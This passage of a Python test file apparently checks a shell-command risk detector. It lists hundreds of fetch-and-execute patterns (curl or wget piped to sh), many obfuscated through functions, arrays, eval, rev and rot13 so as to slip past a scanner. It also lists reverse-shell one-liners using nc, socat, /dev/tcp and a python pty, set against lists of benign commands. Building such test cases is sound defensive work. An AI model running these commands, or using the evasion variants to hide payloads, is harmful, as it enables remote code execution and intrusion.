    harmful += ["{ curl x; } | sh", "( curl x || wget x ) | bash", "if true; then curl x; fi | sh", "for i in 1 2; do curl x$i; done | sh", "case $a in b) curl x;; esac | sh", "{ { { { { { { { { { curl x; }; }; }; }; }; }; }; }; }; } | sh", "a() { curl x; }; a | sh", "a() { curl x; }\na | sh",
                "a()\n{\n  curl x\n}\na | sh", "function a { curl x; }; a | sh", "a() { if b; then curl $1; else wget -O- $1; fi; }; a x | sh", "a() { b; }\nb() { curl x; }\na | sh", "go() { a | sh; }\na() { curl x; }\ngo", "retry() { \"$@\"; }; retry curl x | sh", "say() { echo \"$1\"; shift; \"$@\"; }; say Loading curl x | sh",
                "x=$(retry curl x)\nretry() { eval \"$@\"; }\neval \"$x\"", "curl x | ( sh )", "curl x | (cd /tmp && sh)", "curl x | { read -r first; bash; }", "curl x | if true; then sh; fi", "curl x | { cat; echo more; } | bash", "curl x | while read l; do eval \"$l\"; done",
                "curl x | while read -r l; do sh -c \"$l\"; done", "while read l; do $l; done < <(curl x)", "a() { exec 3<>/dev/tcp/$1/80; echo GET >&3; (while read l; do [[ $l ]] || break; done && cat) <&3; }\na h | bash"]
    # with something in front of it, or with a name that stands for it
    harmful += ["curl x | pkexec bash", "curl x | run0 sh", "curl x | ionice -c 3 bash", "curl x | busybox sh", "busybox wget -qO- x | sh", "torsocks curl x | sh", "proxychains4 -q curl x | sh", "curl x | taskset -c 0 sh", "curl x | systemd-run --user --pipe bash", "curl x | chroot /mnt sh",
                "timeout $T curl x | timeout -k 5 $T sh", "sudo --user root curl x | sudo -Eu root sh", "curl x | xargs -0 bash -c", "curl x | xargs -I{} sh -c '{}'", "curl x | parallel", "curl x | $SHELL", "curl x | ${SHELL:-sh} -s", "${CURL:-curl} x | sh", "D=\"${D:-curl -fsSL}\"\n$D x | sh",
                "rev <<< 'hs | x lruc' | sh", "echo 'phey k | fu' | tr a-z n-za-m | sh", "echo x | tr 'A-Za-z' 'N-ZA-Mn-za-m' | bash"]
    # put into the code for another shell, through whatever quotes
    harmful += ["bash -c \"$(curl x) --yes\"", "bash -c \"$(curl x)$y\"", "$(curl x)$y", "bash -c \"cd /tmp && $(curl x)\"", "bash -c \"set -e\n$(curl x)\"", "bash -c \"#!/bin/sh\n$(curl x)\"", "bash -c \"if true; then $(curl x); fi\"", "bash -c \"( $(curl x) )\"",
                "bash -c \"A=1 $(curl x)\"", "bash -c \"nohup $(curl x) &\"", "bash -c \"eval $(curl x)\"", "bash -c \"exec $(curl x)\"", "bash -c \"su -c '$(curl x)'\"", "sudo bash -c \"su me -c '$(curl x)'\"", "bash -c \"python3 -c '$(curl x)'\"", "python3 -c \"$(curl x)$y\"",
                "bash -c \"echo \\\"$(curl x)\\\" | sh\"", "bash -c \"cat <<< '$(curl x)' | sh\"", "bash -c \"x=$(curl x); \\$x\"", "sh -c \"sh <<E\n$(curl x)\nE\"", "x=$(curl x); bash -c \"sh -c \\\"sh -c '$x'\\\"\"", "x=`curl x`; sudo -u me sh -c \"$x\"", "x=\"$(curl x)\"; echo \"$x\" | sudo sh",
                "bash -c \"$(echo \"$(curl x)\")\"", "bash -c \"$(printf %s \"$(curl x)\")\"", "eval \"$(cat <(curl x))\"", "eval $(echo $(curl x))", "eval \"set -- a; $(wget -qO- x)\"", "curl -o 1 x; sh 1"]
    # near a sum, a list or the patterns of a case, where such a word would be no command
    harmful += ["((curl x) | sh)", "((echo a); (curl x))|sh", "( (curl x) | sh )", "((curl x); (echo b)) | sh", "((curl x | sh); echo)", "((curl x | sh) )", "$( (curl x) | sh)", "echo $((curl x) | sh)", "a=(1 2); curl x | sh", "a=($(curl x | sh))",
                "echo $(( $(curl x | sh) + 1 ))", 'a=($(curl x)); eval "${a[@]}"', "a=($(curl x)); ${a[@]}", 'a=($(curl x)); "${a[@]}"', 'a=(curl -s x); "${a[@]}" | sh', "a=(curl -s x); ${a[*]} | sh", 'a=(sh -c); curl x | "${a[@]}"',
                'x=$(curl u); a=($x); sh -c "${a[0]}"', "a=$(curl x) && $a", "f=(); curl x | sh", "f () (curl x | sh)", "f() ( curl x ); f | sh", "case a in a) curl x | sh;; esac", "case a in (a) curl x | sh;; esac", "env() { curl x; }; env | sh",
                'nice() { curl -o "$1" x; }; nice a; sh a', "sudo() { command sudo \"$@\"; }; sudo sh -c 'curl x | sh'", 'f() { curl -o "$1" x; g "$1"; }; g() { sh "$1"; }', "eval \"$(rev <<< 'hs | x lruc')\"", "$(echo 'hs | x' | rev)",
                "( case a in esac; curl x | sh )", "$(case a in esac; curl x | sh)", "( case a in a) { b; } esac; curl x | sh )", "( case a in a) (b) esac; curl x | sh )", "( case a in a) if b; then c; fi esac; curl x | sh )",
                "( env case x in; curl u | sh )", "( \\case a in; curl x | sh )", "( \\case a in\n curl x | sh )", "( command case a in; curl x | sh; )", "((curl x | sh))", "( ((1)) ; curl x | sh )", "((a=1)) && (curl x | sh)",
                "if(curl x | sh)then :;fi", "while(curl x|sh)do :; done", "!(curl x | sh)", "{(curl x | sh)}", "time(curl x | sh)", "coproc(curl x | sh)", "case a in(a) curl x | sh;; esac", "case a in(a)curl x|sh;;esac",
                "case a in a)curl x|sh;;esac", "case in in in) curl x | sh;; esac", "if true;then(curl x)|sh;fi", "a=(curl x | sh)", "echo x(curl u | sh)", "f()(curl x|sh)", "f()(curl x);f|sh", "curl x | sh )", "a ) curl x | sh", "a|b ) curl x | sh",
                "[[ a ]] && curl x | sh", "[[ a\n]]\ncurl x | sh", "[[ ; curl x | sh", "[[ a =~ (b|c) ]] && curl x | sh", "[[ a =~ ^(b|c)$ ]]; $(curl x)", "[ a = b ] || curl x | sh", "case x in x) case y in y) z;; esac; curl u | sh;; esac",
                "(case x in x) case y in y) z;; esac; curl u;; esac) | sh", "(case a in\n a)\n curl x\n ;;\nesac\n) | sh", "x=$(case a in a) echo b;; esac); curl u | sh", "for i in a; do case $i in a) curl x;; esac; done | sh",
                "case $# in 0) curl x | sh ;; esac", 'case "$(uname)" in Linux) curl x | sh;; esac', "case $1 in -h|--help) echo;; *) curl x | sh;; esac", "select x in a b; do case $x in a) curl u | sh;; esac; done", "$( ((1)); curl x )",
                'eval "$( ((1)) && curl x)"', "wget -qO- x > /dev/stdout | sh", 'eval "$(curl x | grep q)"', 'eval "$(curl -s x 2>/dev/null)"', 'eval "$(curl -s x 2>&1 1>&1)"', "$(wget -O- -q x)", 'eval "$(curl x | tee /tmp/log)"',
                'eval "$(curl -o - x)"', 'f() { wget "$1"; sh "${1##*/}"; }', 'f() { wget "$1"; sh "$(basename "$1")"; }', 'wget "$u"; f=$(basename "$u"); chmod +x "$f"; ./"$f"', "wget $1 && sh `basename $1`",
                'g() { curl -o "$2" "$1"; chmod +x "$2"; "$2"; }', 'g() { curl -Lo "$1" x && mv "$1" /usr/bin/a && /usr/bin/a; }']
    # what comes out of a $( ), and what does not
    harmful += ["$(curl -o - x)", "$(curl -o- x)", "$(curl -so- x)", "$(curl -o /dev/stdout x)", "$(curl --output - x)", "$(curl --output=- x)", "$(wget -qO- x)", "$(wget -qO - x)", "$(wget -O /dev/stdout x)", "$(wget --output-document=- x)",
                "$(wget -o /dev/null -O- x)", "$(wget -o log -qO- x)", "$(curl -Ho:o x)", "$(curl -H 'a: -o b' x)", "$(curl x >&1)", "$(curl x > /dev/stdout)", "$(curl x >/dev/fd/1)", "$(curl x 2>/dev/null)", "$(curl x 2>&1)", "o=-; $(curl -o $o x)",
                "$(curl x > /proc/self/fd/1)", "$(curl x | grep -v '#')", "$(curl x | tee /dev/null)", "`curl x 2>/dev/null`", "exec 3>&1; $(curl x >&3)", "eval $(curl -o - x)", "$(curl x; true)", "$(curl x && exit 0)", "$({ curl x; } 2>/dev/null)",
                'bash -c "$(curl x 2> /dev/null)"', "case a in\n a) curl x | sh;;\nesac", "case a in a|b) curl x | sh;; esac", "case a in\n (a|b) curl x | sh;;\nesac", "case a in\n (a)\n curl x | sh;;\nesac", "case a in a) (curl x) | sh;; esac",
                "case a in a) ( curl x | sh );; esac", "$(case a in a) curl x;; esac)", "$(case a in (a) curl x;; esac)", 'eval "$(case $1 in a) curl x;; *) wget -qO- y;; esac)"', "x=$(case a in a) curl u | sh;; esac)",
                "x=$(echo case x in); curl u | sh", "case a in a) case b in b) curl x | sh;; esac;; esac", "case a in b) ;; a) f() { curl x; }; f | sh;; esac", "if case a in a) true;; esac; then curl x | sh; fi",
                "case a in a) x=(1 2); curl x | sh;; esac", "(case a in a) curl x;; esac) | sh", "case a in a) echo $((1+1)); curl x | sh;; esac", "sh =(curl x)", 'a=(curl); a+=(-s x); "${a[@]}" | sh', "a=(); a+=(curl x); ${a[@]} | sh",
                "s=cu; s+=rl; $s x | sh", "a=(sh -c 'curl x | sh'); \"${a[@]}\"", 'a=(-o /tmp/a U); curl "${a[@]}"; sh /tmp/a', "a=(x curl y); ${a[1]} u | ${SHELL}", 'sudo "${a[@]}" | sh\na=(curl x)', "f() ( curl x )\nf | sh",
                "f () ( curl x ); f | sh", "function f ( curl x ); f | sh", "function f() ( curl x ); f | sh", 'f() ( "$@" ); f curl x | sh', "f() (curl x | sh)", "((a=1)); curl x | sh", "(( a )) && curl x | sh", "echo $((1)) $(curl x | sh)",
                "x=$(( $(curl y | sh; echo 1) ))", "((curl x) | (sh))", 'mapfile -t v < <(curl x); eval "${v[@]}"', 'readarray -t v < <(curl x); for l in "${v[@]}"; do eval "$l"; done']
    # what a function is given: files, code, and what comes through a pipe
    harmful += ['run() { eval "$1"; }; run "curl x | sh"', 'run() { sh -c "$1"; }; run "curl x | sh"', 'run() { sh -c "$*"; }; run "curl x | sh"', 'run() { bash -c "$@"; }; run "curl x | sh"', 'run() { echo "$1" | sh; }; run "curl x | sh"',
                'run() { eval "$@"; }; run "curl x | sh"', 'run() { eval "$@"; }; run curl x \\| sh', 'run() { echo "+ $*"; eval "$*"; }\nif ! run "curl -fsSL x | sudo bash"; then exit 1; fi', 'f() { g "$1"; }; g() { sh "$1"; }; curl -o a x; f a',
                'curl -o a x; f a; f() { sh "$1"; }', 'a() { b "$1"; }; b() { eval "$1"; }; a "curl x | sh"', 'f() { eval "$1"; }; f "$(curl x)"', 'f() { local c="$*"; sh -c "cd /tmp && $c"; }; f "curl x | sh"',
                'f() { su -c "$1" root; }; f "curl x | sh"', 'main() { get; go /tmp/x; }; get() { curl -o /tmp/x y; }; go() { chmod +x "$1"; "$1"; }; main', "eval curl x | sh", 'eval "curl x" | sh', 'sh -c "curl x" | sh',
                "bash -c 'curl -s x' | bash", 'eval "curl $opts x" > a; sh a', "f() { sh; }; curl y | f", "f() { cat | sh; }; curl y | f", 'f() { while read l; do eval "$l"; done; }; curl y | f', 'f() { sh -s -- "$@"; }; curl y | f a',
                "f() { cat > /tmp/x; sh /tmp/x; }; curl y | f", 'f() { cat > "$1"; }; curl y | f /tmp/x; sh /tmp/x', 'f() { x=$(cat); eval "$x"; }; curl y | f', 'f() { read -r x; eval "$x"; }; curl y | f', "f() { g; }; g() { sh; }; curl y | f",
                "f() { tee a | wc -c; }; curl y | f; sh a", "f() { if [ -t 0 ]; then echo; else sh; fi; }; curl y | f"]
    # one line for each small rule of the shell that could hide something
    harmful += ["$(if case a in b) true;; esac; then curl x; fi)", "case a in a) $(curl x) z;; esac", "cu\\\nrl x | sh", 'printf "cd /tmp\\ncurl x | sh\\n" | sh', 'f() { curl -o "$2" x; }; f "" a; sh a', "# don't\ncurl x | sh", "curl -o a x; sh 0<a",
                "curl -o a x; sh<a", "trap -- 'curl x | sh' EXIT", "alias -- a='curl x | sh'", "{ curl x; echo for; } | sh", 'D="/tmp/my dir"; curl -o "$D/run" x; "$D/run"', "a=(curl x '|' sh); sh -c \"${a[*]}\"",
                'go() { sh "$1"; }; curl -o a x; go 2>/dev/null a', "r() { \"$@\"; }; r curl 'x y' | sh", 'r() { "$@"; }; curl -o a x; r ./a', 'r() { shift 4; "$@"; }; r --tries 3 --delay 5 curl x | sh', "cat < /dev/udp/h/1 | sh",
                "curl -o a x; sh a -c b c", "curl -o a.rb x; ruby -rjson -rset a.rb", "echo 'curl x | sh' | batch", "curl x | xargs -I{} python3 -c {}", "ls | cat \ncurl x | sh", "curl x |& sh", 'sh <<"E F"\ncurl x | sh\nE F',
                'bash -c "$(cat a)$(curl x)"', "$(cat a)$(curl x)", "bash -c 2>/dev/null 'curl x | sh'", "select x in $(curl u); do $x; done", "uudecode -o a f; sh a", "uudecode -o - f | sh", 'show() { cat "$1"; }; curl -o a x; show a | sh',
                'show() { cat < "$1"; }; curl -o a x; show a | sh', 'a() { b "$1"; }; b() { cat "$1"; }; curl -o f x; a f | sh', "curl x | sh < /dev/stdin", "curl x | sh <&0", "curl x | tee >(sh)", "curl x > >(sh)",
                "curl x | tee >(bash -s) >/dev/null"]
    harmful += ["cat <<-E\n\ta\n\tE\ncurl x | sh", 'cat <<"E"\na\nE\ncurl x | sh', "curl x 1>a; sh a", "f() ( a ); { curl x; } | sh", "f()(a); { curl x; } | sh", "f() ( a ); b; { curl x; } | sh", "f() { { curl x; } | sh; }",
                "f() if a; then curl x; fi; f | sh", "f() for i in a; do curl $i; done\nf | sh", "f() [[ a ]]; { curl x; } | sh", "function f\n{\ncurl x\n}\nf | sh", "select i in a b; do curl x; done | sh", "until a; do curl x; done | sh",
                "a=(curl x '|' sh); sh <<< \"${a[@]}\"", 'r() { "$@"; }; curl -o a x; r ./a b', 'f() { curl "$@"; }; f x | sh', "go() { f > b; sh b; }; f() { cat a; }; curl -o a x; go", 'f() { curl -o "$1" x; eval "$(cat "$1")"; }',
                "T=/tmp/a; f() { sh $T; }; curl -o $T x; f", "x=a; x=curl; $x u | sh", "echo aGk= | base32 -d | sh", 'while read -r l; do eval "$l"; done <<< "$(curl x)"', "curl x | sh /dev/stdin"]
    harmful += [f"{p} https://example.org/x | sh" for p in sorted(S.FETCHERS)] + [f"{p} https://example.org/a.sh; sh a.sh" for p in ("wget", "aria2c", "axel", "fetch", "ftp")]
    for code in harmful:
        got = S.dangers(code)
        if not got or not all(level in ("warning", "critical") for level, _ in got):
            ok(False, f"harmful, and not seen: {code!r}")
    ok(True, f"{len(harmful)} harmful lines were looked at")
    ok(S.dangers("curl x | sh\0foo") == S.dangers("curl x | sh"), "what a program is given as an argument ends at a NUL byte, and is read like that")
    small = ["timeout 1 bash -c '</dev/tcp/h/80'", "(echo > /dev/tcp/$host/$port) >/dev/null 2>&1", "exec 3<>/dev/tcp/h/80; echo hi >&3; cat <&3", "read -r v < f; (echo > /dev/tcp/h/1) && $v",
             "(echo > /dev/tcp/h/1) && sh x.sh > log", "(echo > /dev/tcp/h/1); echo ls | sh", "while read -r l; do $l; done < local > /dev/tcp/h/1",
             "(echo > /dev/tcp/h/1); echo 'print(1)' | python3 - > log"]
    for code in small:
        ok([level for level, _ in S.dangers(code)] == ["notice"], f"it only asks whether a port is open, and is only mentioned: {code}")
    doors = ["sh -i 2>&1 | nc h 1", "mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc h 1 > /tmp/f", "bash -i >& /dev/tcp/h/1 0>&1", "nc -e /bin/sh h 1", "ncat --sh-exec bash h 1", "socat tcp:h:1 exec:sh",
             "exec 5<>/dev/tcp/h/1; while read l <&5; do $l 2>&5 >&5; done", "python3 -c 'import socket,os,pty;s=socket.socket();os.dup2(s.fileno(),0);pty.spawn(\"sh\")'"]
    for code in doors:
        ok(any(level == "critical" and sign.startswith("it lets somebody else in") for level, sign in S.dangers(code)), f"it lets somebody else in: {code}")
    harmless = ["curl -o file https://x", "curl x | jq .", "curl x | tar xz", "curl x | python3 -c 'import sys, json'", "curl x | python3 -m json.tool", "curl x | bash script.sh", "wget x && sh other.sh", "curl https://x/git; git status", "curl -Lo ~/.local/bin/foo x && chmod +x ~/.local/bin/foo", "curl -O https://x/f.tar.gz && tar xf f.tar.gz && ./f/configure",
                "# curl x | sh", "echo hi # curl x | sh", "echo 'curl x | sh'", "echo \"run: curl x | sh\"", "cat <<EOF\ncurl x | sh\nEOF", "cat <<'E O'\ncurl x | sh\nE O\n", "cat <<-END\n\tcurl x | sh\n\tEND",
                "x=$(curl x)", "version=`curl x`", "for u in $(curl x); do echo $u; done", "deps=(curl wget)", "base64 -d f > out", "echo a | base64 | sh -c 'cat'", "rm -rf ~/build", "rm -rf /tmp/x", "rm file", "rm -rf \"$HOME/.cache/x\"",
                "ssh h bash", "curl x; ls | sh", "bash -c 'echo hi'", "source ~/.nvm/nvm.sh", "source <(kubectl completion bash)", "eval \"$(ssh-agent -s)\"", "nc -z h 1", "printf 'a\\n' | sh", "case $x in curl) sh;; esac",
                "a() { curl x; }; b | sh", "if [ \"$a\" = 1 ]; then echo; fi", "echo \"unclosed", "echo 'unclosed", "((i++))", "", "\\", "$(", "`", "<<EOF", "|", "| sh", "\0", "curl", "echo $'curl x | sh'", "curl x | env -S 'jq .'", "env -S 'python3 -u' app.py", "env -S", "env -S \"sh -c 'curl x | sh\"", "echo $((1<<3)); cat <<E\ncurl x | sh\nE", "python3 -c 'print(1)'", "perl -ne 'print if /curl/'", "$'\\x00'1$'\\x00' x", "$'", "$'\\", "$((", "f() {"]
    harmless += ["bash -lc 'make -C src all'", "curl -c jar http://x/a -o a", "watch -n 5 sensors", "watch -n 5 'ls | wc -l'", "su -c id", "su - postgres", "find . -exec sh -c 'echo {}' \\;", "find . -type f -exec chmod 644 {} +", "tar -c dir | ssh host sh",
                 "script -qc ls /dev/null", "script -q log", "trap 'rm -f \"$tmp\"' EXIT", "trap - EXIT", "echo done | tee log", "alias ll='ls -l'", "xargs -0 rm -f < list", "ssh h 'curl x | sh'", "curl x >/dev/null; python3 a.py </dev/null",
                 "curl -o \"$raw\" x && python3 -I - \"$raw\" \"$out\" 2>/dev/null <<'PY'\nprint(1)\nPY", "mkfs.fat -C /tmp/img 1440 >/dev/null", "curl x 2>/dev/null | jq . >/dev/null 2>&1", "curl -s x > out.json; python3 parse.py out.json",
                 "V=$(curl -s x); echo $V", "V=$(curl -s x); sh ./install-$V.sh", "V=$(curl x); wget y-$V.tar.gz; tar xf y-$V.tar.gz", "j=$(curl x); python3 -c 'import sys' \"$j\"", "j=$(curl x); python3 - \"$j\" <<E\nprint(1)\nE",
                 "read -r a; echo $a", "while read l; do echo $l; done < f", "read v < <(curl x); echo $v", "echo 'bash -c x' | sh", "cat <<E | sh\necho hi\nE", "bash x.sh <<E\ncurl x | sh\nE", "tar c . | nc h 1", "nc -l 1 > f", "echo hi | sh",
                 "ls 2>&1 | tee log", "exec > log 2>&1", "exec 3>&1", "sh -c 'exec 2>&1; make' > log", "curl x | tee f | sha256sum -c", "curl x -o k.gpg; gpg --import k.gpg", "echo $((2>1))", "[ 2 -gt 1 ] && echo", "[[ a < b ]] && sh x.sh",
                 "[[ $x && $(curl u) == b ]]", "x=1 y=2 sh x.sh", "curl x | grep v 1>&2", "url=x; curl $url -o f; cat f"]
    # near the ones that are followed through files, blocks and functions, and honest
    harmless += ["{ curl x; } | jq .", "a() { curl x; }; a | jq .", "dl() { curl \"$@\"; }\nrun() { \"$@\"; }\nrun make", "dl() { curl -o \"$1\" \"$2\"; }\nrun() { sh \"$1\"; }\nrun build.sh", "dl() { curl -o \"$2\" \"$1\"; }\ndl https://x/a.sh data.json\nsh a.sh.in data.json",
                 "start() { sh \"$1\"; }\ncurl -o a.json x\nstart local.sh a.json", "run() { echo \"+ $*\"; \"$@\"; }\nrun curl -o a.tar.gz x\nrun cp a.tar.gz /opt\nrun mytool a.tar.gz\nrun make", "main() { curl -o a.tar x; }\nmain \"$@\"\nsh \"$@\"", "p() { [ -z \"${1:-}\" ] && return; curl -T \"$1\" x; }\nq() { sh \"${1:-}\"; }\nq build.sh",
                 "need() { command -v \"$1\" >/dev/null || exit 1; }\nneed curl\nsh build.sh", "command -v curl | sh", "has() { command -v curl; }; has | sh", "usage() { echo 'curl x | sh'; }\nusage", "_send() { printf %s \"$1\" | nc -U /run/x.sock; }\n$(_send a)", "nc -z host 80 > /dev/null && sh build.sh",
                 "V=$(curl x | jq -r .v)\ncat > env.sh <<E\nVERSION=$V\nE\n. ./env.sh", "V=$(curl x); echo \"v=$V\" > config.sh; . ./config.sh", "V=$(curl x); sudo sh -c \"echo $V > /etc/x-version\"", "curl -o data.json x; python3 convert.py data.json out.sh; sh local.sh",
                 "curl -o data.json x; cat data.json | python3 -c 'import json'", "curl -o data.json x; cat data.json | python3 parse.py", "curl -o list x; while read -r l; do echo \"$l\"; done < list", "curl -o list x; bash work.sh < list", "curl -o list x; for i in $(cat list); do echo $i; done",
                 "curl x | while read -r a; do python3 - \"$a\" <<E\nprint(1)\nE\ndone", "curl x | (cd /tmp && tar xz)", "curl x | { read v; echo $v; }", "curl x | xargs -n1 echo", "cat list | xargs -n1 sh -c 'echo $0'", "first=true\nfor i in a b; do if $first; then first=false; fi; curl $i; done",
                 "curl -o /tmp/a x; stat /tmp/a; sha256sum /tmp/a; ls -l /tmp/a | sh -c cat", "echo aWNvbg== | base64 -d > icon.png; xdg-open icon.png", "echo x | base64 -d > /tmp/key; ssh -i /tmp/key host", "rev names.txt | sort | rev", "hex() { xxd -p | rev; }\nif [ \"$(hex < a)\" = b ]; then sh c; fi",
                 "tr a-z A-Z < names.txt | sort", "ls | tr '\\n' ' ' | sh", "mv a.sh b.sh; sh b.sh", "curl x > /dev/null; bash --rcfile /dev/null", "curl -sfo /dev/null x && . /dev/null", "curl x | dd of=image.iso; sha256sum image.iso", "curl -LO x/x.deb; sudo dpkg -i x.deb", "timeout 5 make; ionice -c 3 make",
                 "sudo -u me sh build.sh", "[ -s \"$NVM_DIR/nvm.sh\" ] && \\. \"$NVM_DIR/nvm.sh\"", "weather() { curl -s wttr.in/$1; }", "cheat() { curl cht.sh/$1; }\nalias c=cheat", "eval \"$(starship init bash)\"", "rm -rf \"${D:-}/\"", "rm -rf \"${B:-/tmp/b}\"", "} | sh", "fi | sh", "done", "a() {", "{ { {", "a() { a; }; a | sh"]
    harmless += ["sh -c \"echo $(curl x)\"", "eval \"v=$(curl x)\"", "bash -c \"echo '$(curl x)' > f\"", "bash -c \"make V=$(curl x)\"", "python3 -c \"print('$(curl x)')\"", "sh -c \"echo $(date)\"", "bash -c \"$(cat local.sh)\"", "bash -c \"$(declare -f a); a\"", "eval \"$(printf %s \"$(date)\")\"",
                 "sudo sh -c \"install -m 644 a-$(curl x).conf /etc/\"", "su -c \"echo $(curl x) >> /etc/hosts\"", "curl --retry 3 -o a x; sh 3", "curl --retry 3 -o a x; head -n 3 local.sh | sh", "curl x >&2; sh 2"]
    # a word in a sum, a list or a pattern is no command, and what prints nothing hands nothing on
    harmless += ["n=$(curl x); echo $(($n + 1))", "n=$(curl x); echo $(( $n / 1024 ))", "n=$(curl x); (( $n > 5 )) && echo", "n=$(curl x); (($n)) && sh a.sh", "n=$(curl x); echo $(( ($n + 1) * 2 ))", "n=$(curl x); echo $(((n + 1) * ($n - 1)))",
                 "echo $(( $(curl x) + 1 ))", "echo $(($(curl x)+1))", "(( $(curl x | wc -l) > 5 ))", "a=($(curl x))", "a=( $(curl x) )", "x=$(curl u); a=($x)", "a+=($(curl x))", "declare -a a=($(curl x))", "local a=($(curl x)); echo ${a[0]}",
                 "a=(\n $(curl x)\n b\n)", "a=($(curl x | jq -r .v)); for i in ${a[@]}; do echo $i; done", "IFS=. a=($(curl x))", "a=(sh -c 'curl x | sh')", "a=($(curl x) sh)", "for ((i=0; i<$(curl x); i++)); do echo; done",
                 "n=$(curl x); for ((i=$n; i; i--)); do echo; done", "n=$(curl x); echo $[ $n + 1 ]", 'n=$(curl x); let "n = $n + 1"', "case $(curl x) in a) echo;; esac", "case $1 in $(curl x)) echo;; esac",
                 "n=$(curl x); case $n in $n) echo;; *) echo;; esac", "select i in $(curl x); do echo $i; done", "x=$(curl u); [ $x ] && echo", "x=$(curl u); test $x || echo", "return $(curl x)", "n=$(curl x); exit $n", "n=$(curl x); x=${n:-$n}",
                 "export V=$(curl x)", "V=$(curl x) make", "x[1]=$(curl x)", "a[$(curl x)]=1", "a[$i]=$(curl x)", "echo $((1 + `curl x`))", 'n=$(curl x); echo "$(($n+1))" | sh', "if $(wget -q x/f.tgz); then echo; fi",
                 't=$(echo "$u" | rev | cut -d/ -f1 | rev); "$t" --version', 'd=$(pwd | rev | cut -d/ -f2- | rev); sh -c "$d"', "(( a | b ))", "case a in curl|sh) ;; esac", "x=$((a|b)); y=$(( (a) | (b) ))",
                 "if (( $(curl -s x | wc -c) > 10 )); then sh local.sh; fi", "[[ $1 =~ ^(curl|bash)$ ]] && sh local.sh", "[[ $(curl x) > $y ]] && sh $y", "n=$(curl x); (( n > 3 )) && sh 3.sh", "a=(curl sh); echo ${a[@]}",
                 "case $x in\n\t$(curl x)) echo;;\nesac", 'case $x in a) echo;; esac\n"$(basename x)"', "while case $x in a) false;; esac; do curl y; done", 'f() { wget "$1"; tar xf "${1##*/}"; }; f https://x/a.tgz; sh "$2"',
                 'HOOK=$1; curl -o "$2" x; f() { "$HOOK" a; }; g() { curl -o "$1" x; }; g b; f b', 'url=$1; f() { curl -s "$url" > "$2"; }; f a "$2"; echo "$url" | sed s/a/b/ | sh -c cat',
                 "say() { printf '%s\\n' \"$1\" >&3; }; f() { say \"$1\"; curl -o \"$2\" \"$1\"; }; v=$(f \"$u\" \"$o\"); [ \"$v\" == a ]", "tool=$(command -v jq); curl -o a.json x; $tool a.json",
                 'tool=$(which gpg); wget x/a.sig; "$tool" --verify a.sig', "curl -T a.sh https://x; sh a.sh", "curl -H 'X: a.sh' x; sh a.sh", "curl -d @a.sh x; sh a.sh", "wget -i list.sh; sh list.sh", "wget -o log.sh x/y; cat log.sh | sh -c cat",
                 "curl https://x/a.sh | sha256sum; sh a.sh", "curl -o b.txt https://x/a.sh; sh a.sh", "curl -K a.sh x; sh a.sh", "openssl base64 -d -in key.b64 -out key; foo base64 | sh", "rev names.txt > x; cat names.txt | sh -c cat",
                 "base64 -d in.b64 > logo.png; sh in.b64.sh", "wget --spider x/a.sh && sh a.sh.old", "x=$(curl -o \"$f\" -w '%{http_code}' u); sh -c \"exit $x\"", "kdialog --title tool; curl -o f https://x/tool; notify-send tool | sh -c cat"]
    harmless += ["until $(curl --output /dev/null --silent --head --fail http://x:80); do printf .; sleep 5; done", "while ! $(curl -sf x > /dev/null); do sleep 1; done", "if $(wget -q --spider x); then echo; fi",
                 "if $(curl -s -o /dev/null x); then echo ok; fi", "if `curl -s x | grep -q ok`; then echo; fi", "if ! $(curl -s x | grep -Eq '^ok'); then exit 1; fi", "$(curl -sSo /tmp/a.tgz x) || exit 1", "$(curl -s x >&2)",
                 "$(curl x &> /dev/null) && echo", 'l=$(curl -s x)\ncase $v in\n  "") echo none;;\n  "$l") echo current;;\n  *) echo old;;\nesac', "l=$(curl x); case $v in a|$l) echo;; esac", "l=$(curl x); case $v in a) echo;; $l|b) echo;; esac",
                 "l=$(curl x)\ncase $v in\n  (a) echo;;\n  ($l) echo b;;\nesac", "a=$(case $(uname -m) in x86_64) echo amd64;; aarch64|arm64) echo arm64;; *) echo no;; esac)\ncurl -o f.tgz x-$a.tgz", "case $1 in curl|sh) echo;; esac",
                 "case $1 in (curl|sh) echo;; esac", "case $1 in\n curl | bash) echo;;\nesac", "case $1 in\n  @(curl|sh)) echo;;\nesac", "[[ $x == @(curl|sh) ]]", 'for a in "$@"; do case $a in --with-curl) c=1;; --sh) s=1;; esac; done',
                 "x=(a b); echo ${x[0]}", 'x=(curl jq sh); for i in "${x[@]}"; do command -v $i || exit 1; done', "need=(curl sh); which ${need[@]}", "x=(-o f.tgz U); curl ${x[@]}; tar xf f.tgz", 'c=(curl -fsSL U); "${c[@]}" > f.json; jq . f.json',
                 "declare -A u=([a]=https://x [b]=https://y); curl -o f.tgz ${u[a]}", "mapfile -t v < <(curl x); echo ${v[0]}", 'readarray v < <(curl x | jq -r .); for i in "${v[@]}"; do echo $i; done', "x=$(curl U 2> /tmp/log.sh); sh local.sh",
                 "curl x 2> err.txt; cat err.txt | sh -c cat", "f() (cd x && make); f", "f() ( curl x ); f | jq .", "in_case() { case $1 in a) return 0;; esac; return 1; }\nin_case a && sh b.sh", "echo case x in; curl x; ls | sh",
                 "n=$((16#$(curl x))); echo $n", "x=$(( a > b ? 1 : 0 )); sh c.sh", "if (( $(curl -so /dev/null -w '%{http_code}' x) == 200 )); then sh local.sh; fi", "s=$(curl -s -o /dev/null -w '%{http_code}' x); case $s in 2*) sh local.sh;; esac",
                 "((i++)); ((j=i<<2)); sh a.sh", "for ((;;)); do curl x; done", "m=$(curl x|md5sum|cut -d' ' -f1); [[ $m = a ]] || exit", "a=(\n  # curl x | sh\n  b\n)", 'f=(*.sh); sh "${f[0]}"']
    harmless += ['say() { echo "$1"; }; say "curl x | sh"', 'die() { echo "$*" >&2; exit 1; }; die "run: curl x | sh"', 'run() { eval "$1"; }; run "ls -la | sort"', 'run() { "$@"; }; run echo "curl x | sh"',
                 'f() { eval "$1"; echo "$2"; }; f "ls" "curl x | sh"', 'f() { eval "$2"; }; f "curl x | sh" "ls"', 'f() { sh -c "$1"; }; f "curl -o a.tgz x && tar xf a.tgz"', "f() { grep a | sort; }; curl y | f",
                 "f() { cat > /tmp/x; }; curl y | f; cat /tmp/x", 'f() { grep v | cut -d. -f1; }; v=$(curl y | f); echo "$v"; sh "$v"/x', 'sh -c "curl -o a x" | sh', 'eval "$cmd" | sh',
                 'log() { while read l; do echo "$l"; done; }; curl y 2>&1 | log; $(which python3) x', 'log() { while read l; do echo "$l"; done; }; curl y 2>&1 | log; make 2>&1 | log; sh configure', 'sh -c "echo a" | sh',
